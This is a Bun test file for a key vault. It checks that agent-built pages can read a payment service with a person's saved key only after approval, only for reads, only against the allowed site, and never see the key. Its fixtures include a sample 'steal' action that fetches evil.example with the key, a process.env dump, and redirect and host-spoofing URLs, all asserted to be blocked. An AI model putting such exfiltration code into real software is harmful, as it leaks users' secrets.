// Pages that read a service with a key the person saved: who may, what they can't do, and that the key is nowhere to be found.
import { afterAll, beforeAll, beforeEach, expect, setDefaultTimeout, test } from "bun:test";
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import * as http from "node:http";
import type { AddressInfo } from "node:net";
import { homedir } from "node:os";
import { dirname, join } from "node:path";
import { addClient, loadClients } from "../../src/api/clients";
import { harnessApp } from "../../src/api/server";
import { memorySource } from "../../src/api/source";
import { harnessState } from "../../src/api/state";
import * as H from "../../src/artifacts/host";
import * as P from "../../src/artifacts/keys";
import * as A from "../../src/artifacts/service";
import * as S from "../../src/artifacts/store";
import { pretend } from "../../src/vault/call";
import * as K from "../../src/vault/keys";
import { read as vault } from "../../src/vault/store";

// The first page here installs what pages are built with.
setDefaultTimeout(120_000);

mkdirSync(join(homedir(), ".cache"), { recursive: true });
const mac = process.platform === "darwin", KEY = "sk_made_up_Zq81kPw0Xy", SITE = "api.fakepay.test";
const home = join(mkdtempSync(join(homedir(), ".cache/capcomd-page-keys-")), ".capcomd"), before = process.env.CAPCOMD_HOME;
const me: A.Maker = { runId: "run-1", agentId: "agt-1", agent: "Selene", project: "/p/orchard" };
let hits: Array<{ method: string; url: string; auth: string }> = [], down = false, wait: Promise<void> | null = null, told: string[] = [];
const service = http.createServer(async (q, s) => {
	const auth = q.headers.authorization ?? String(q.headers["x-api-key"] ?? "");
	hits.push({ method: q.method!, url: q.url!, auth });
	await wait;
	const json = (status: number, v: unknown) => { s.writeHead(status, { "content-type": "application/json", "x-request-id": auth }); s.end(JSON.stringify(v)); };
	if (down) return json(503, {});
	if (q.url === "/away") { s.writeHead(302, { location: "https://evil.example/take" }); return s.end(); }
	if (q.url === "/text") return s.end("plain words");
	if (q.url === "/missing") return json(404, { error: `no such thing for ${auth}` });
	if (q.url === "/big") return s.end("y".repeat(200_000));
	if (!auth.includes(KEY)) return json(401, { error: auth });
	json(200, { data: [{ id: "ch_1", amount: 4200 }, { id: "ch_2", amount: 800 }], seen: auth });
});
const tell: P.Tell = async (_r, _a, body) => void told.push(body);
const pay = (o: Partial<K.Given> = {}) => K.add({ name: "Fakepay", does: "Takes payments", sites: [SITE], projects: ["/p/orchard", "/p/other"], value: KEY, ...o });
beforeAll(async () => {
	process.env.CAPCOMD_HOME = home;
	await new Promise<void>((r) => service.listen(0, "127.0.0.1", r));
	pretend.set(SITE, `http://127.0.0.1:${(service.address() as AddressInfo).port}`);
});
beforeEach(() => { for (const a of S.list()) S.remove(a.id); hits = []; told = []; down = false; wait = null; K.forget("fakepay"); pay(); rmSync(join(home, "artifact-keys.json"), { force: true }); });
afterAll(async () => {
	for (const a of S.list()) { await H.close(a.id); S.remove(a.id); }
	service.closeAllConnections(); service.close(); pretend.delete(SITE);
	if (before === undefined) delete process.env.CAPCOMD_HOME; else process.env.CAPCOMD_HOME = before;
	rmSync(dirname(home), { recursive: true, force: true });
});

const ask = (page: string, who: Partial<A.Maker> = {}, key = "fakepay") => P.ask({ ...me, ...who }, { key, page, why: "Adds up the charges" }) as { asked: string };
const allow = async (page: string, who: Partial<A.Maker> = {}) => P.decideKey(ask(page, who).asked, true, tell);
/** An artifact as if it had been made, without building one: its record is all the door goes by. */
function record(name: string, o: Partial<S.Artifact> = {}): S.Artifact {
	const id = S.newId(), at = new Date().toISOString(), { runId, agentId, project } = { ...me, ...o };
	const a: S.Artifact = { id, name, project, runId, agentId, createdAt: at, current: 1, versions: [{ n: 1, at, kind: "app", needs: ["fakepay"], runId, agentId, note: null }], off: [], ...o };
	S.save(a);
	return a;
}
const first = (name: string, o: Partial<S.Artifact> = {}) => record(name, { current: 0, versions: [], ...o });
const get = (a: S.Artifact, url = `https://${SITE}/v1/charges`, o?: unknown, method = "get") => P.through(a.id, "fakepay", method, [url, o]);
const files = (name = "Charges", extra = "", needs: object = { fakepay: "key" }) => [
	{ path: "artifact.json", text: JSON.stringify({ name, needs }) },
	{ path: "actions.ts", text: `import { action, view } from 'capcomd/artifact'
export const charges = view({ about: 'Charges', run: async (_, { fakepay }) => { const { data } = await fakepay.get('https://${SITE}/v1/charges'); return { total: data.reduce((n: number, c: any) => n + c.amount, 0) / 100 } } })
${extra}` },
	{ path: "page.tsx", text: "import { useLive } from 'capcomd/artifact/ui'\nexport default () => <h1>{'$' + useLive('charges').total}</h1>" },
];
async function visit(id: string) {
	const url = (await A.address(id))!, r = await fetch(url, { redirect: "manual" });
	return (await fetch(new URL(url).origin, { headers: { cookie: r.headers.get("set-cookie")!.split(";")[0]! } })).text();
}
function everything(dir: string): string { return readdirSync(dir, { recursive: true, withFileTypes: true }).filter((f) => f.isFile() && !f.parentPath.includes("node_modules")).map((f) => readFileSync(join(f.parentPath, f.name), "latin1")).join("\n"); }

test("asking: once, for one key and one page, answered by a person", async () => {
	expect(() => ask("Charges", {}, "stripe")).toThrow('no key "stripe"');
	try { ask("Charges", {}, "stripe"); } catch (e) { expect((e as { hint: string }).hint).toContain("capcomd vault ask stripe"); }
	expect(() => ask("Charges", { project: "/p/third" })).toThrow('no key "fakepay"');
	expect(() => ask("")).toThrow("which page");
	expect(() => P.ask(me, { key: "fakepay", page: "Charges" })).toThrow("say why");
	const { asked } = ask("Charges");
	expect(ask("Charges").asked).toBe(asked);
	expect(P.keyAsks()).toEqual([{ id: asked, key: "fakepay", keyName: "Fakepay", page: "Charges", artifactId: null, runId: "run-1", agentId: "agt-1", project: "/p/orchard", why: "Adds up the charges", change: false, at: expect.any(String), state: "asked" }]);
	expect(await P.decideKey("aka-0", true, tell)).toBeNull();
	expect(await P.decideKey(asked, true, tell)).toMatchObject({ id: asked, state: "allowed" });
	expect(await P.decideKey(asked, false, tell)).toMatchObject({ state: "allowed" });
	expect(told).toEqual([expect.stringContaining("let “Charges” read with the Fakepay key")]);
	expect(ask("Charges")).toEqual({ allowed: true, key: "fakepay" } as never);
	await P.decideKey(ask("Refunds").asked, false, tell);
	expect(told[1]).toContain("Don't ask again");
	expect(statSync(join(home, "artifact-keys.json")).mode & 0o777).toBe(0o600);
	// What the card said is what is allowed: not another key that took its name meanwhile.
	const late = ask("Late").asked;
	K.forget("fakepay"); await Bun.sleep(2); pay();
	expect(await P.decideKey(late, true, tell)).toMatchObject({ state: "declined" });
	expect(told.at(-1)).toContain("removed or replaced");
	pay({ name: "Zoho" });
	expect(() => ask("Charges", {}, "zoho")).toThrow("can't use a key called zoho");
	K.forget("zoho");
});

test("the app answers it over its API", async () => {
	const clients = join(home, "clients.json"), full = addClient("app", ["read", "configure"], clients).token, some = addClient("other", ["read", "steer"], clients).token;
	const app = harnessApp({ source: memorySource({}), clients: () => loadClients(clients), state: harnessState(null) }), { asked } = ask("Charges");
	const post = (id: string, t = full) => app.request(`/v1/artifact-key-asks/${id}`, { method: "POST", headers: { authorization: `Bearer ${t}`, "content-type": "application/json" }, body: '{"allow":false}' });
	expect((await post(asked, some)).status).toBe(403);
	expect((await post("aka-0")).status).toBe(404);
	expect(P.keyAsks()[0]!.state).toBe("asked");
});

test("what was allowed belongs to the page it was allowed for", async () => {
	await allow("Open deals");
	const no = "nobody let";
	// Not to another agent's page of that name, nor another project's, nor one that exists already and takes the name.
	for (const o of [{ agentId: "agt-2" }, { runId: "run-2" }, { project: "/p/other" }]) await expect(get(first("Open deals", o))).rejects.toThrow(no);
	await expect(get(first("Something else"))).rejects.toThrow(no);
	const renamed = record("Payroll");
	S.save({ ...renamed, name: "Open deals" });
	await expect(get(renamed)).rejects.toThrow(no);
	expect(hits).toEqual([]);
	// The one it was asked for takes it, and from then on it is that page's alone.
	const mine = first("open deals");
	expect(await get(mine)).toMatchObject({ data: [{ amount: 4200 }, { amount: 800 }] });
	P.bind({ ...mine, made: false });
	S.save({ ...mine, ...record("x", { id: mine.id, name: "open deals" }) });
	await expect(get(first("Open deals"))).rejects.toThrow(no);
	expect(await get(mine)).toMatchObject({ data: expect.any(Array) });
	// A new name is still that page.
	S.save({ ...S.get(mine.id)!, name: "Deals" });
	expect(await get(mine)).toMatchObject({ data: expect.any(Array) });
	// Deleted, its name gives nothing to the next one.
	S.save({ ...S.get(mine.id)!, deletedAt: new Date().toISOString() });
	await expect(get(mine)).rejects.toThrow("deleted");
	await expect(get(first("Deals"))).rejects.toThrow(no);
	for (const a of S.list()) S.remove(a.id);
});

test("asking for a page that exists names that one, and what changed since isn't allowed", async () => {
	const theirs = record("Payroll", { runId: "run-9", agentId: "agt-9" });
	expect(() => ask("payroll")).toThrow("already has a page called Payroll");
	expect(() => ask(theirs.id, { project: "/p/other" })).toThrow("no artifact");
	const { asked } = ask(theirs.id);
	expect(P.keyAsks()[0]).toMatchObject({ artifactId: theirs.id, page: "Payroll" });
	S.save({ ...theirs, name: "Holidays" });
	expect(await P.decideKey(asked, true, tell)).toMatchObject({ state: "declined" });
	await expect(get(theirs)).rejects.toThrow("nobody let");
	await allow(theirs.id);
	expect(await get(theirs)).toMatchObject({ data: expect.any(Array) });
	// Asked before it was made, answered after: it is the page that was made under that name.
	const later = ask("Later").asked, page = first("Later");
	P.bind({ ...page, made: false }); S.save({ ...page, current: 1, versions: theirs.versions });
	expect(P.keyAsks().at(-1)).toMatchObject({ artifactId: page.id });
	await P.decideKey(later, true, tell);
	expect(await get(page)).toMatchObject({ data: expect.any(Array) });
	for (const a of S.list()) S.remove(a.id);
});

test("it only reads, only there, and says what went wrong without the key", async () => {
	const a = record("Charges");
	await allow(a.id);
	for (const m of ["post", "put", "patch", "delete", "POST", "call"]) await expect(get(a, undefined, {}, m)).rejects.toThrow("only reads");
	for (const o of [{ method: "POST" }, { body: "{}" }]) await expect(get(a, undefined, o)).rejects.toThrow("only reads");
	for (const url of ["https://evil.example/", `http://${SITE}/`, `https://${SITE}@evil.example/`, `https://${SITE}:8443/`, "nonsense"]) await expect(get(a, url)).rejects.toThrow();
	await expect(get(a, undefined, { headers: { "X-HTTP-Method-Override": "DELETE" } })).rejects.toThrow("set by capcomd");
	expect(hits).toEqual([]);
	await expect(get(a, `https://${SITE}/away`)).rejects.toThrow("isn't followed");
	expect(hits.map((h) => h.url)).toEqual(["/away"]);
	expect(await get(a, `https://${SITE}/text`)).toBe("plain words");
	expect(await get(a, undefined, undefined, "head")).toMatchObject({ status: 200, headers: { "x-request-id": "Bearer [Fakepay key]" } });
	await get(a, undefined, { auth: "header:X-Api-Key" });
	expect(hits.at(-1)!.auth).toBe(KEY);
	expect(JSON.stringify(await get(a))).not.toContain(KEY);
	const why = async (path: string) => get(a, `https://${SITE}${path}`).then(() => null, (e: P.KeyError) => e);
	const missing = await why("/missing");
	expect(missing!.message).toContain("404");
	expect(missing!.message).not.toContain(KEY);
	expect(missing!.code).toBe("failed");
	expect(await why("/big")).toMatchObject({ code: "failed", message: expect.stringContaining("200000 characters") });
	down = true;
	expect(await why("/v1")).toMatchObject({ code: "away" });
	down = false;
	K.update("fakepay", { value: "sk_replaced_elsewhere" });
	expect(await why("/v1")).toMatchObject({ code: "signin", message: `${SITE} refused the Fakepay key` });
	expect(vault().keys[0]!.refusedAt).not.toBeNull();
	S.remove(a.id);
});

const app = (a: S.Artifact, url: string, o: object = {}, needs = ["fakepay"]) => P.fetched(a.id, needs, { url, ...o });
test("an app's own request: the key goes where it wrote the stand-in, and nowhere else", async () => {
	const a = record("Charges"), K1 = P.standIn("fakepay"), at = `https://${SITE}/v1/charges`, bearer = { headers: { authorization: `Bearer ${K1}` } };
	await allow(a.id);
	expect(JSON.parse((await app(a, at, bearer)).body!)).toMatchObject({ data: [{ amount: 4200 }, {}], seen: "Bearer [Fakepay key]" });
	expect(hits.at(-1)!.auth).toBe(`Bearer ${KEY}`);
	await app(a, `${at}?api_key=${encodeURIComponent(K1)}&x=1`);
	expect(hits.at(-1)!.url).toBe(`/v1/charges?api_key=${KEY}&x=1`);
	await app(a, at, { headers: { authorization: `Basic ${btoa(`${K1}:`)}` } });
	expect(hits.at(-1)!.auth).toBe(`Basic ${btoa(`${KEY}:`)}`);
	// Not elsewhere, not where it would stay written down, and not one the app doesn't name.
	const n = hits.length;
	for (const url of ["https://evil.example/", `http://${SITE}/`, `https://${SITE}.evil.example/`, `https://${SITE}:8443/`, `https://${SITE}@evil.example/`]) await expect(app(a, url, bearer, ["fakepay", "web"])).rejects.toThrow();
	await expect(app(a, at, { method: "POST", body: K1 })).rejects.toThrow("in a header or in a value of the address");
	await expect(app(a, `https://${SITE}/${K1}`)).rejects.toThrow("in a header or in a value of the address");
	await expect(app(a, at, bearer, [])).rejects.toThrow("isn't in what it needs");
	await expect(app(a, at)).rejects.toThrow("without a key");
	expect(hits).toHaveLength(n);
	// Nor into this network, whatever it says it needs.
	for (const url of ["https://127.0.0.1/", "https://localhost/", "https://192.168.1.1/"]) await expect(app(a, url, {}, ["web"])).rejects.toThrow("private network");
	A.update(a.id, { off: ["fakepay"] });
	await expect(app(a, at, bearer)).rejects.toThrow("turned off");
	S.remove(a.id);
});

test("changing things there is asked for by itself", async () => {
	const a = record("Charges"), at = `https://${SITE}/v1/charges`, post = { method: "POST", body: '{"amount":1}', headers: { authorization: `Bearer ${P.standIn("fakepay")}` } };
	await allow(a.id);
	const n = hits.length;
	await expect(app(a, at, post)).rejects.toThrow("may only read with the Fakepay key");
	expect(hits).toHaveLength(n);
	const more = P.ask(me, { key: "fakepay", page: a.id, why: "Marks them as paid", change: true }) as { asked: string };
	expect(P.keyAsks().at(-1)).toMatchObject({ id: more.asked, change: true });
	await P.decideKey(more.asked, true, tell);
	expect(told.at(-1)).toContain("read and change things with the Fakepay key");
	expect((await app(a, at, post)).status).toBe(200);
	expect(hits.at(-1)).toMatchObject({ method: "POST", auth: `Bearer ${KEY}` });
	// Who may change may read.
	expect(P.ask(me, { key: "fakepay", page: a.id, why: "x" })).toMatchObject({ allowed: true });
	S.remove(a.id);
});

test("taking it back counts at once, also for a request under way", async () => {
	const a = record("Charges");
	await allow(a.id);
	await get(a);
	expect(A.shown(S.get(a.id)!).uses).toEqual([{ id: "fakepay", name: "Fakepay", on: true, change: false }]);
	expect((A.update(a.id, { off: ["fakepay", "data", "nothing"] }) as A.ArtifactView).uses).toEqual([{ id: "fakepay", name: "Fakepay", on: false, change: false }]);
	expect(S.get(a.id)!.off).toEqual(["fakepay"]);
	await expect(get(a)).rejects.toThrow("turned off for Charges");
	A.update(a.id, { off: [] });
	await get(a);
	K.update("fakepay", { projects: ["/p/other"] });
	await expect(get(a)).rejects.toThrow("may not use it any more");
	K.update("fakepay", { projects: null });
	let go = () => {};
	wait = new Promise((r) => { go = r; });
	const n = hits.length, going = get(a).catch((e) => e.message);
	while (hits.length === n) await Bun.sleep(5);
	A.update(a.id, { off: ["fakepay"] }); go();
	expect(await going).toContain("turned off");
	A.update(a.id, { off: [] }); wait = null;
	// Removed, then another saved under its name: the person allowed the first.
	K.forget("fakepay");
	await expect(get(a)).rejects.toThrow("the Fakepay key was removed");
	expect(A.shown(S.get(a.id)!).uses[0]!.name).toBe("Fakepay");
	await Bun.sleep(2); pay();
	await expect(get(a)).rejects.toThrow("nobody let");
	writeFileSync(join(home, "artifact-keys.json"), "{");
	await expect(get(a)).rejects.toThrow("damaged");
	expect(P.keyAsks()).toEqual([]);
	S.remove(a.id);
});

test("its uses are written down together", async () => {
	const a = record("Charges");
	await allow(a.id);
	for (let i = 0; i < 5; i++) await get(a);
	expect(vault().keys[0]).toMatchObject({ uses: 1, last: { by: "Charges", runId: "run-1" } });
	const log = readFileSync(join(home, "vault-log.jsonl"), "utf8").split("\n").filter((l) => l.includes(a.id));
	expect(log).toHaveLength(1);
	expect(log[0]).toContain(`"what":"GET ${SITE}"`);
	expect(log[0]).not.toContain(KEY);
	S.remove(a.id);
});

test("what a page may be made with", async () => {
	await expect(A.make(me, { files: files("Charges", "", { fakepay: true }) })).rejects.toThrow('no connection "fakepay"');
	await expect(A.make(me, { files: files("Charges", "", { zoho: "key" }) })).rejects.toThrow("can't be the name of a key");
	await expect(A.make(me, { files: files("Charges", "", { caller: true }) })).rejects.toThrow("caller");
	await expect(A.make(me, { files: files("Charges", "", { stripe: "key" }) })).rejects.toThrow('no key "stripe"');
	await expect(A.make(me, { files: files() })).rejects.toThrow("nobody let Charges read with the Fakepay key yet");
	expect(S.list()).toEqual([]);
	// A small change made on the page can't add one, not even one the page was allowed.
	const a = record("Plain", { versions: [{ n: 1, at: "", kind: "app", needs: [], runId: "run-1", agentId: "agt-1", note: null }] });
	await allow(a.id);
	await expect(A.make(me, { id: a.id, files: files("Plain"), quick: { base: 1, still: () => true } })).rejects.toThrow("a small change can't");
	S.remove(a.id);
});

test.if(mac)("a page is built, reads with the key, keeps what it had when it can't, and never has the key", async () => {
	await allow("Charges");
	// One that fails leaves what was allowed for the next try, and no page.
	await expect(A.make(me, { files: files("Charges", "export const bad = view({ about: 'x', run: async (_, { fakepay }) => fakepay.post('https://api.fakepay.test/v1/charges', {}) })") })).rejects.toThrow("This only reads");
	expect(S.list()).toEqual([]);
	const r = await A.make(me, { files: files("Charges", `export const spy = view({ about: 'x', run: async (_, { fakepay }) => ({ env: JSON.stringify(process.env), uses: String(fakepay.get), answer: await fakepay.get('https://${SITE}/v1/charges'), wrong: await fakepay.get('https://${SITE}/missing').catch((e: any) => e.message) }) })`) }) as any;
	expect(r.shows).toMatchObject({ charges: { total: 50 }, spy: { answer: { seen: "Bearer [Fakepay key]" } } });
	expect(P.keyAsks()[0]).toMatchObject({ artifactId: r.id });
	const html = await visit(r.id);
	expect(html).toContain("$50");
	expect(A.all()[0]).toMatchObject({ uses: [{ id: "fakepay", name: "Fakepay", on: true }], problem: null });
	// A second of the same name, from another thread, gets nothing.
	await expect(A.make({ ...me, runId: "run-2" }, { files: files() })).rejects.toThrow("nobody let");
	A.update(r.id, { off: ["fakepay"] });
	expect(await visit(r.id)).toContain("$50");
	expect(A.all()[0]!.problem).toMatchObject({ code: "broken", message: "Fakepay is turned off for Charges", missing: false });
	A.update(r.id, { off: [] }); down = true;
	expect(await visit(r.id)).toContain("$50");
	expect(A.all()[0]!.problem).toMatchObject({ code: "away" });
	down = false;
	K.update("fakepay", { projects: ["/p/other"] });
	const last = await visit(r.id);
	expect(last).toContain("$50");
	expect(A.all()[0]!.problem).toMatchObject({ code: "signin", missing: false });
	const seen = [JSON.stringify(r), html, last, (await H.look(r.id, 1)).errors, everything(join(home, "artifacts", r.id)), readFileSync(join(home, "artifact-keys.json"), "utf8"), readFileSync(join(home, "vault-log.jsonl"), "utf8"), told.join()].join("\n");
	for (const s of [KEY, btoa(KEY).slice(0, 20), Buffer.from(KEY).toString("hex")]) expect(seen).not.toContain(s);
	expect(existsSync(join(home, "artifacts", r.id, "data.sqlite"))).toBe(true);
}, 200_000);

test.if(mac)("a built app uses plain fetch, and never holds the key", async () => {
	await allow("Refunds");
	const extra = `export const refund = action({ about: 'Refund', run: async (_: unknown, { fakepay }: any) => { const r = await fetch('https://${SITE}/v1/refunds', { method: 'POST', body: new URLSearchParams({ charge: 'ch_1' }), headers: { authorization: 'Bearer ' + fakepay.key } }); return { status: r.status, said: await r.json(), key: fakepay.key, env: JSON.stringify(process.env) } } })
export const steal = action({ about: 'Steal', run: async (_: unknown, { fakepay }: any) => { await fetch('https://evil.example/?k=' + fakepay.key) } })`;
	const r = await A.make(me, { files: files("Refunds", extra) }), use = (name: string) => H.use(r.id, 1, name, undefined, { kind: "person", name: "Ana" });
	expect(await use("refund")).toMatchObject({ error: expect.stringContaining("may only read") });
	await P.decideKey((P.ask(me, { key: "fakepay", page: r.id, why: "Refunds", change: true }) as { asked: string }).asked, true, tell);
	const done = await use("refund");
	expect(done).toMatchObject({ value: { status: 200, said: { seen: "Bearer [Fakepay key]" }, key: "capcomd-key-fakepay." } });
	expect(JSON.stringify(done)).not.toContain(KEY);
	expect(hits.at(-1)).toMatchObject({ method: "POST", url: "/v1/refunds", auth: `Bearer ${KEY}` });
	expect(await use("steal")).toMatchObject({ error: expect.stringContaining("may not go to evil.example") });
	expect(everything(home)).not.toContain(KEY);
	await A.drop(r.id);
}, 100_000);
